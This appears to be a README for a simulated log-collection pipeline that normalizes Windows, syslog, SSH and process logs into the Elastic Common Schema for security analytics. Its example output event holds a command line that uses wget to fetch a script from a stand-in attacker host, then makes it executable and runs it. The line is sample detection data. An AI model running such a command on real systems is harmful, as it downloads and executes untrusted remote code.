# Simulated Log Collection and ECS Normalization Pipeline

This project simulates the collection of log data from various sources, normalizes it into the Elastic Common Schema (ECS), and outputs a unified dataset ready for behavioral analysis.

## Project Purpose

The primary goal is to demonstrate a pipeline that can:
1.  **Collect Data**: Ingest logs from diverse systems (simulated here). This includes Windows Event Logs, Linux syslogs, SSH logs, and process activity.
2.  **Process Data**: Normalize and parse the collected data into a consistent schema (ECS). This makes cross-source analysis feasible.
3.  **Output Data**: Produce a structured dataset suitable for security analytics, threat hunting, or behavioral modeling.

## Project Structure

The project is organized into the following main directories and files:

-   `log_collector/`: Contains modules for collecting data from different sources.
    -   `windows_event_log.py`: Simulates Windows Event Log data.
    -   `linux_syslog.py`: Simulates Linux syslog messages.
    -   `ssh_log.py`: Simulates SSH authentication logs.
    -   `process_activity.py`: Simulates process creation and activity events.
-   `log_parser/`: Contains modules related to parsing and data transformation.
    -   `ecs_mapper.py`: Provides the core function (`create_ecs_event`) for mapping raw log data to the Elastic Common Schema (ECS) using the `elastic-ecs-py` library.
-   `output_handler/`: Contains modules for outputting the processed data.
    -   `file_writer.py`: Writes the collected ECS events to a file in JSON Lines format.
-   `tests/`: Contains unit tests for the various components of the pipeline.
    -   `test_*.py`: Individual test files for collectors, mappers, and output handlers.
-   `main.py`: The main script to orchestrate the entire pipeline: data collection, processing, and output.
-   `requirements.txt`: Lists the Python dependencies required for this project.
-   `README.md`: This documentation file.
-   `output_data/`: (Default directory for output files, created when `main.py` is run with default settings)

## Setup and Installation

1.  **Clone the repository (if applicable)**
    ```bash
    # git clone <repository_url>
    # cd <repository_directory>
    ```

2.  **Create a virtual environment (recommended)**
    ```bash
    python3 -m venv venv
    source venv/bin/activate  # On Windows: venv\Scripts\activate
    ```

3.  **Install dependencies**
    ```bash
    pip install -r requirements.txt
    ```

## Running the Pipeline

The main pipeline is executed using `main.py`.

```bash
python main.py [options]
```

**Options:**

-   `--output_file <path>`: Specifies the path for the output file where collected events will be stored. The format is JSON Lines (one JSON object per line).
    -   Default: `output_data/collected_events.jsonl`
-   `--num_process_events <number>`: Specifies how many simulated process activity events to generate.
    -   Default: `10`

**Example:**

To run the pipeline and save the output to a custom file:
```bash
python main.py --output_file my_custom_output.jsonl --num_process_events 20
```

## Output Format

The output is a file in JSON Lines format (`.jsonl`), where each line is a complete JSON object representing a single event normalized to the Elastic Common Schema (ECS).

**Example ECS Event (structure may vary based on event type):**
```json
{
  "@timestamp": "2023-10-28T12:00:00.123456Z",
  "ecs": {
    "version": "1.12.0" // or the version provided by elastic-ecs-py
  },
  "message": "Process /bin/bash (PID: 12345) started.",
  "event": {
    "kind": "event",
    "category": "process",
    "action": "process_started",
    "provider": "process_activity_simulator",
    "original": "Simulated process event: Process /bin/bash (PID: 12345) process_started."
    // ... other event.original fields if any were in the source data dict
  },
  "host": {
    "hostname": "server02"
  },
  "process": {
    "pid": 12345,
    "name": "/bin/bash",
    "command_line": "/bin/bash -c 'wget http://attacker.com/script.sh -O /tmp/s.sh && chmod +x /tmp/s.sh && /tmp/s.sh'",
    "parent": {
      "pid": 1001
    }
  },
  "user": {
    "name": "root"
  }
  // ... other ECS fields depending on the event (e.g., source.ip, destination.ip)
}
```

## Running Tests

Unit tests are located in the `tests/` directory and can be run using Python's `unittest` module:

```bash
python -m unittest discover tests
```
Or, to run a specific test file:
```bash
python tests/test_linux_syslog.py
```
